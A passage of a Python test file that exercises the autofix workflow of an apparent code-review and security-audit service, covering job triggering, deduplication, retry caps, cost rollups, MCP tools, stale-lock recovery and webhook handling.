    settings = Settings(data_dir=tmp_path / "data", BISECT_REQUIRE_AUTH=False, autofix_enabled=True)
    app = create_app(settings)

    def _override_db():
        s = factory()
        try:
            yield s
        finally:
            s.close()

    app.dependency_overrides[get_db] = _override_db
    client = TestClient(app)

    repo, finding = _seed_repo_and_finding(db, full_name="roe-ai/api-demo", security_autofix_mode="manual")

    # Settings PATCH updates autofix modes
    patch_resp = client.patch(
        f"/api/settings/repos/{repo.id}",
        json={"security_autofix_mode": "auto", "test_autofix_mode": "off"},
    )
    assert patch_resp.status_code == 200
    assert patch_resp.json()["security_autofix_mode"] == "auto"
    assert patch_resp.json()["test_autofix_mode"] == "off"

    # Trigger Auto-PR via REST API
    trig = client.post(
        "/api/audits/security/autofix",
        json={"finding_ids": [finding.id]},
    )
    assert trig.status_code == 200
    data = trig.json()
    assert data["status"] == "queued"
    job_id = data["job"]["id"]
    assert data["job"]["repository"] == "roe-ai/api-demo"

    # Duplicate trigger returns already_active
    trig_dup = client.post(
        "/api/audits/security/autofix",
        json={"finding_ids": [finding.id]},
    )
    assert trig_dup.status_code == 200 and trig_dup.json()["status"] == "already_active"

    # List & overview include autofix_jobs and autofix_mode
    listed = client.get("/api/audits/security/autofix")
    assert listed.status_code == 200 and len(listed.json()["items"]) == 1

    overview = client.get("/api/audits/security/overview")
    assert overview.status_code == 200
    ov = overview.json()
    assert ov["kpis"]["autofix_active_count"] == 1
    assert len(ov["autofix_jobs"]) == 1
    assert ov["repositories"][0]["autofix_mode"] == "auto"

    # Cancel releases finding claim when no PR opened yet
    cancel = client.post(f"/api/audits/autofix/{job_id}/cancel")
    assert cancel.status_code == 200 and cancel.json()["status"] == "closed"
    db.expire_all()
    assert db.get(RepoAuditFinding, finding.id).status == "open"  # type: ignore[union-attr]

    # Retry cap at 6 iterations returns 409
    with factory() as s:
        jrow = s.get(AuditAutofixJob, job_id)
        assert jrow is not None
        jrow.status = "needs_human"
        jrow.iteration = 6
        jrow.cost_usd = 0.42
        s.commit()
    retry_capped = client.post(f"/api/audits/autofix/{job_id}/retry")
    assert retry_capped.status_code == 409

    # Retry below cap succeeds
    with factory() as s:
        jrow = s.get(AuditAutofixJob, job_id)
        assert jrow is not None
        jrow.iteration = 3
        s.commit()
    retry_ok = client.post(f"/api/audits/autofix/{job_id}/retry")
    assert retry_ok.status_code == 200
    assert retry_ok.json()["job"]["max_iterations"] == 4
    assert retry_ok.json()["job"]["status"] == "queued"

    # Usage analytics rolls up AuditAutofixJob.cost_usd into audit spend
    with factory() as s:
        now = datetime.now(UTC)
        usage = get_usage_analytics(
            s,
            AnalyticsFilters(start_time=now - timedelta(days=30), end_time=now + timedelta(days=1)),
        )
        assert usage["totals"]["audit_cost_usd"] >= 0.42
        assert usage["budget"]["mtd_audit_usd"] >= 0.42

    # MCP tools: list_repositories, list_audit_autofix_jobs, trigger_audit_autofix
    with factory() as s:
        repos_mcp = call_server_mcp_tool(s, settings, user={"login": "jordan"}, name="list_repositories", args={})
        assert repos_mcp["repositories"][0]["security_autofix_mode"] == "auto"

        jobs_mcp = call_server_mcp_tool(
            s,
            settings,
            user={"login": "jordan"},
            name="list_audit_autofix_jobs",
            args={"audit_kind": "security", "repo": "roe-ai/api-demo"},
        )
        assert len(jobs_mcp["items"]) == 1

        # Trigger via MCP deduplicates against the active retried job
        trig_mcp = call_server_mcp_tool(
            s,
            settings,
            user={"login": "jordan"},
            name="trigger_audit_autofix",
            args={"audit_kind": "security", "finding_ids": [finding.id]},
        )
        assert trig_mcp["status"] == "already_active"
        assert trig_mcp["job"]["id"] == job_id


def test_autofix_review_gate_non_retryable_stale_claim_cancel_reopen_and_ready_dedup(
    tmp_path: Path,
) -> None:
    factory, db = _make_session()
    bare_origin, _, base_sha = _init_git_repo_with_bare_remote(tmp_path)
    repo, finding = _seed_repo_and_finding(db, full_name="roe-ai/regress", security_autofix_mode="manual")
    repo.reviews_enabled = True
    repo.trigger_mode = "push"
    db.commit()
    settings = Settings(autofix_enabled=True, autofix_max_iterations=3, auth_scope="org")
    fake_gh = _FakeAutofixGitHub(bare_origin, base_sha)

    # 1. Stale pre-PR lock expiry releases finding claims back to `open`
    job_stale, _ = enqueue_autofix_job(
        db, settings, repo=repo, audit_kind="security", requested_by="jordan", finding_ids=[finding.id]
    )
    job_stale.status = "running"
    job_stale.locked_at = datetime.now(UTC) - timedelta(minutes=60)
    db.commit()
    assert reclaim_stale_autofix_jobs(db, stale_lock_minutes=25) == 1
    db.commit()
    db.refresh(finding)
    assert finding.status == "open" and finding.claimed_by is None

    # 2. Failed ReviewJob (auth/budget/infra error) goes straight to `needs_human` without self-heal loop
    pr = fake_gh.create_pull_request(
        "roe-ai", "regress", title="Draft PR", body="body", head="main", base="main", draft=True
    )
    job_auth = AuditAutofixJob(
        repo_id=repo.id,
        audit_kind="security",
        trigger_type="manual",
        requested_by="jordan",
        status="awaiting_gates",
        finding_ids_json=[finding.id],
        pr_number=pr["number"],
        pr_node_id=pr["node_id"],
        head_sha=base_sha,
        is_draft=True,
        iteration=1,
        max_iterations=3,
        last_pushed_at=datetime.now(UTC) - timedelta(minutes=2),
        next_poll_at=datetime.now(UTC) - timedelta(seconds=5),
    )
    db.add(job_auth)
    db.add(
        ReviewJob(
            repo_id=repo.id,
            pr_number=pr["number"],
            head_sha=base_sha,
            trigger_type="autofix",
            triggered_by="jordan",
            status="failed",
            error_message="Trigger unauthorized under personal auth scope",
        )
    )
    db.commit()
    fake_gh.check_runs_by_sha[base_sha] = [
        {"name": "pytest", "status": "completed", "conclusion": "success"}
    ]
    res_infra = poll_awaiting_autofix_jobs(factory, settings, gh_factory=lambda: fake_gh)  # type: ignore[arg-type]
    assert res_infra == [{"job_id": job_auth.id, "status": "needs_human"}]

    # 3. Cancelled Auto-PR job (status='closed') still reopens linked `in_pr` findings when PR closes unmerged
    job_auth.status = "closed"
    finding.status = "in_pr"
    finding.linked_pr_number = pr["number"]
    db.commit()
    reconcile_autofix_jobs_for_closed_pr(db, repo_id=repo.id, pr_number=pr["number"], merged=False)
    db.commit()
    db.refresh(finding)
    assert finding.status == "open" and finding.linked_pr_number is None

    # 4. Promoting an Auto-PR (`ready_for_review` webhook) skips duplicate review when SHA already reviewed
    now = datetime.now(UTC)
    pr_row = PullRequest(
        repo_id=repo.id,
        github_id=pr["id"],
        number=pr["number"],
        title="Draft PR",
        author_login=AUTOFIX_BOT_ACTOR,
        state="OPEN",
        is_draft=False,
        base_ref="main",
        head_ref="bisect/autofix/security-x-1",
        head_sha=base_sha,
        created_at_github=now,
        updated_at_github=now,
    )
    db.add(pr_row)
    db.flush()
    db.add(
        BotReviewRun(
            repo_id=repo.id,
            pull_request_id=pr_row.id,
            pr_number=pr["number"],
            source="bisect",
            status="completed",
            shadow_mode=False,
            head_sha=base_sha,
            confidence_score=5,
        )
    )
    db.commit()
    wh_res = handle_github_webhook(
        db,
        settings,
        event="pull_request",
        payload={
            "action": "ready_for_review",
            "sender": {"login": AUTOFIX_BOT_ACTOR, "type": "Bot"},
            "repository": {
                "full_name": "roe-ai/regress",
                "name": "regress",
                "owner": {"login": "roe-ai"},
                "default_branch": "main",
            },
            "pull_request": {
                "id": pr["id"],
                "number": pr["number"],
                "title": "Draft PR",
                "state": "open",
                "draft": False,
                "user": {"login": AUTOFIX_BOT_ACTOR, "type": "Bot"},
                "head": {"ref": "bisect/autofix/security-x-1", "sha": base_sha},
                "base": {"ref": "main", "sha": base_sha},
            },
        },
    )
    assert wh_res["queued_job_id"] is None

